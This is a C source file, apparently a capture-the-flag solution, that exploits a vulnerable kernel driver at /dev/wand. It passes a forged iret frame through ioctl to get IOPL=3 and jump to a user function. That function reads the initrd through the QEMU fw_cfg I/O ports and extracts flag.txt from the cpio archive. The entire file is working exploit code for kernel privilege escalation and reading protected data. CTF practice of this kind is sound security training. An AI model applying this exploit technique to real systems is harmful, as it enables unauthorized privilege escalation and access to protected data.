#define _GNU_SOURCE
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <unistd.h>


struct iret_frame {
    uint64_t rip, cs, rflags, rsp, ss;
};

#define WAND_CAST _IOW('a', 0, struct iret_frame)   // ioctl 指令編號，用於 User Space 向 Kernel Space 傳資料

#define FW_CFG_SEL  0x510           // Selector Port，用於選擇要存取的資料項目
#define FW_CFG_DATA 0x511           // Data Port，用於讀取所選項目的資料
#define FW_CFG_INITRD_SIZE 0x000b   // initrd 大小的項目編號
#define FW_CFG_INITRD_DATA 0x0012   // initrd 原始內容的項目編號

/*用 x86 的 inb 指令，從指定的 I/O Port（輸入／輸出埠）讀取 1 Byte 的資料*/
static inline uint8_t inb_p(uint16_t port) {
    uint8_t value;
    asm volatile("inb %w1, %b0" : "=a"(value) : "Nd"(port));
    return value;
}

static uint32_t hex8(const uint8_t *value) {
    char temporary[9];
    memcpy(temporary, value, 8);
    temporary[8] = '\0';
    return (uint32_t)strtoul(temporary, NULL, 16);
}

static uint32_t align4(uint32_t value) {
    return (value + 3u) & ~3u;
}

static void print_flag(uint8_t *archive, uint32_t size) {
    uint8_t *current = archive;
    uint8_t *end = archive + size;

    while (current + 110 <= end) {
        if (memcmp(current, "070701", 6) != 0) {
            current++;
            continue;
        }

        uint32_t file_size = hex8(current + 54);
        uint32_t name_size = hex8(current + 94);
        char *name = (char *)(current + 110);

        if (name_size > 0 && !strcmp(name, "TRAILER!!!")) break;
        if (name_size > 0 && !strcmp(name, "flag.txt")) {
            uint32_t data_offset = align4(110 + name_size);
            printf("[+] FLAG: %.*s\n", (int)file_size,
                   (char *)(current + data_offset));
            return;
        }

        current += align4(align4(110 + name_size) + file_size);
    }
    fprintf(stderr, "[-] flag.txt not found\n");
}

#define USER_STACK_SIZE (32 * 4096)     // 32 個 4 KB page
static uint8_t user_stack[USER_STACK_SIZE] __attribute__((aligned(16)));

__attribute__((noinline))

static void win(void) {

    // fw_cfg read u32
    uint32_t initrd_size = 0;
    asm volatile("outw %w0, %w1" :: "a"(FW_CFG_INITRD_SIZE), "Nd"(FW_CFG_SEL)); // outw

    // inb_p：每次讀取 1 Byte，共讀取 4 Bytes，組成 initrd_size
    for (int i = 0; i < 4; i++)
        ((uint8_t *)&initrd_size)[i] = inb_p(FW_CFG_DATA);

    // 根據取得的 initrd_size 配置足夠的記憶體 
    uint8_t *archive = malloc(initrd_size);
    if (!archive) {
        perror("malloc");
        exit(1);
    }

    // 讀取完整的 initrd 資料
    asm volatile("outw %w0, %w1" :: "a"(FW_CFG_INITRD_DATA), 
        "Nd"(FW_CFG_SEL));
    for (uint32_t i = 0; i < initrd_size; i++)
        archive[i] = inb_p(FW_CFG_DATA);

    print_flag(archive, initrd_size);
    free(archive);
    exit(0);
}

int main(void) {
    int fd = open("/dev/wand", O_RDWR);
    if (fd < 0) {
        perror("open /dev/wand");
        return 1;
    }

    // 讀取並保存目前 CPU 的 CS、SS 和 RFLAGS 暫存器內容
    uint64_t cs, ss, rflags;
    asm volatile("mov %%cs, %0" : "=r"(cs));
    asm volatile("mov %%ss, %0" : "=r"(ss));
    asm volatile("pushfq; pop %0" : "=r"(rflags));

    rflags |= 0x200;       /* IF */
    rflags |= 0x3000;      /* IOPL = 3 */
    rflags &= ~(1ULL << 10); /* clear DF */

    uint64_t stack_pointer = (uint64_t)(user_stack + USER_STACK_SIZE);
    stack_pointer &= ~0xfULL;
    stack_pointer -= 8;

    struct iret_frame frame = {
        .rip = (uint64_t)win,
        .cs = cs,
        .rflags = rflags,
        .rsp = stack_pointer,
        .ss = ss,
    };
    
    if (ioctl(fd, WAND_CAST, &frame) < 0) perror("ioctl");
    return 1;
}
